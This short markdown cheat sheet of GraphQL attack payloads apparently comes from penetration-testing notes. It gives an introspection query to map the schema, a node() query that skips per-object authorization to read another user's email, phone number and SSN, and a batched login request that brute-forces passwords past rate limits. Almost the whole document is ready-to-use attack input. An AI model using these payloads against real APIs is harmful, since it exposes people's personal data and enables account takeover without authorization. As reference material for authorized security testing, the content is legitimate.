## GraphQL

### Introspection (alone = Informational, but reveals attack surface)
```graphql
{ __schema { types { name fields { name type { name } } } } }
```

### Missing Field-Level Auth
```graphql
# User query returns only own data
{ user(id: 1) { name email } }
# But node() bypasses per-object auth:
{ node(id: "dXNlcjoy") { ... on User { email phoneNumber ssn } } }
```

### Batching Attack (Rate Limit Bypass)
```json
[
  {"query": "{ login(email: \"user@test.com\", password: \"pass1\") }"},
  {"query": "{ login(email: \"user@test.com\", password: \"pass2\") }"},
  "...100 more..."
]
```

